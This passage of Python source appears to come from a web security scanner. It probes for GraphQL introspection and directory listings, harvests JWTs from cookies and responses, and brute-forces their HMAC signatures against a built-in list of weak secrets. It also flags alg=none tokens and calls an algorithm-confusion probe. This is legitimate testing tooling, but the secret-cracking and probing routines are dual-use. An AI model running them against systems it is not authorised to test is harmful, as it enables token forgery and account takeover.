            F.add("Info", f"Discovered Content: /{d}/{word}", url,
                  f"Path exists (HTTP {r.status}) inside the /{d}/ "
                  f"directory — found by recursive discovery. Review "
                  f"whether it should be publicly reachable.",
                  resp=r, cwe="CWE-538")
            if r.status == 200:
                discovered.append(url)
    return sorted(set(discovered))


def dir_listing_check(ctx, pages):
    for url, resp in pages:
        if resp.status == 200 and re.search(r"(Index of /|Directory listing for)",
                                            resp.body or ""):
            ctx.findings.add("Medium", "Directory Listing Enabled", url,
                             "The server returns a browsable directory index.",
                             resp=resp, cwe="CWE-548")


# ------------------------------------------------------------------ GraphQL

def graphql_check(ctx, base):
    client, F = ctx.client, ctx.findings
    parts = urllib.parse.urlsplit(base)
    root = f"{parts.scheme}://{parts.netloc}"
    query = {"query": "{__schema{types{name}}}"}
    for path in ("/graphql", "/api/graphql", "/v1/graphql", "/graphiql"):
        r = client.fetch(root + path, method="POST", data=None,
                         raw_body=json.dumps(query).encode(),
                         content_type="application/json")
        if r.status == 200 and "__schema" in (r.body or ""):
            m = re.search(r'"types"\s*:\s*\[(.{0,300})', r.body, re.S)
            F.add("Medium", "GraphQL Introspection Enabled", root + path,
                  "Full schema is exposed to unauthenticated users — a complete "
                  "map of the API for an attacker.",
                  proof=(m.group(1)[:250] if m else r.body[:250]),
                  resp=r, cwe="CWE-200")
            return


# ------------------------------------------------------------------ JWT

JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*")
WEAK_SECRETS = ["secret", "password", "123456", "key", "jwtsecret", "jwt-secret",
                "your-256-bit-secret", "changeme", "admin", "test", "dev",
                "supersecret", "mysecret", "s3cr3t", "token", "auth",
                "default", "secretkey", "secret123", "qwerty", "letmein"]


def _b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def jwt_check(ctx, pages):
    client, F = ctx.client, ctx.findings
    tokens = set()
    for _name, value in client.cookies():
        if JWT_RE.fullmatch(value or ""):
            tokens.add(value)
    for _u, r in pages:
        for m in JWT_RE.finditer(r.body or ""):
            tokens.add(m.group(0))
        for k, v in r.raw_headers:
            for m in JWT_RE.finditer(v):
                tokens.add(m.group(0))
    resp0 = pages[0][1] if pages else None
    for token in list(tokens)[:5]:
        try:
            head_b64, payload_b64, sig = token.split(".")
            header = json.loads(_b64d(head_b64))
            payload = json.loads(_b64d(payload_b64))
        except Exception:
            continue
        alg = header.get("alg", "?")
        url0 = pages[0][0] if pages else ""
        if alg.lower() == "none":
            F.add("High", "JSON Web Token: alg=none accepted format", url0,
                  "A token with alg=none was found; IF the server "
                  "accepts unsigned tokens, authentication can be "
                  "forged without any key. Acceptance was not proven "
                  "by finding the token — verify by replaying a forged "
                  "alg=none token against an authenticated endpoint.",
                  proof=f"header={header} payload={str(payload)[:150]}",
                  resp=resp0, cwe="CWE-327",
                  confidence="Needs manual confirmation")
            continue
        if alg.upper().startswith("HS"):
            signing_input = f"{head_b64}.{payload_b64}".encode()
            try:
                expected = _b64d(sig)
            except Exception:
                continue
            for secret in WEAK_SECRETS:
                calc = hmac_mod.new(secret.encode(), signing_input,
                                    hashlib.sha256).digest()
                if hmac_mod.compare_digest(calc, expected):
                    F.add("Critical", "JSON Web Token: Weak HMAC Secret", url0,
                          f"The JWT signing secret is '{secret}' — anyone can "
                          f"forge tokens for any user (e.g. flip role to admin).",
                          proof=f"alg={alg} secret='{secret}' payload="
                                f"{str(payload)[:150]}", resp=resp0, cwe="CWE-798")
                    break
            else:
                F.add("Info", "JSON Web Token Detected", url0,
                      f"JWT in use (alg={alg}); subject/claims: "
                      f"{str(payload)[:120]}. Secret not in the common-weak list.",
                      resp=resp0, cwe="CWE-327")
        if alg.upper().startswith(("RS", "PS", "ES")):
            from . import checks3 as _c3
            if not _c3.jwt_confusion_try(
                    ctx, token, header, payload, url0,
                    [u for u, _r in pages]):
                F.add("Info", "JSON Web Token Detected", url0,
                      f"JWT in use (alg={alg}); subject/claims: "
                      f"{str(payload)[:120]}. Asymmetric token; "
                      f"alg-confusion probes did not succeed.",
                      resp=resp0, cwe="CWE-327")
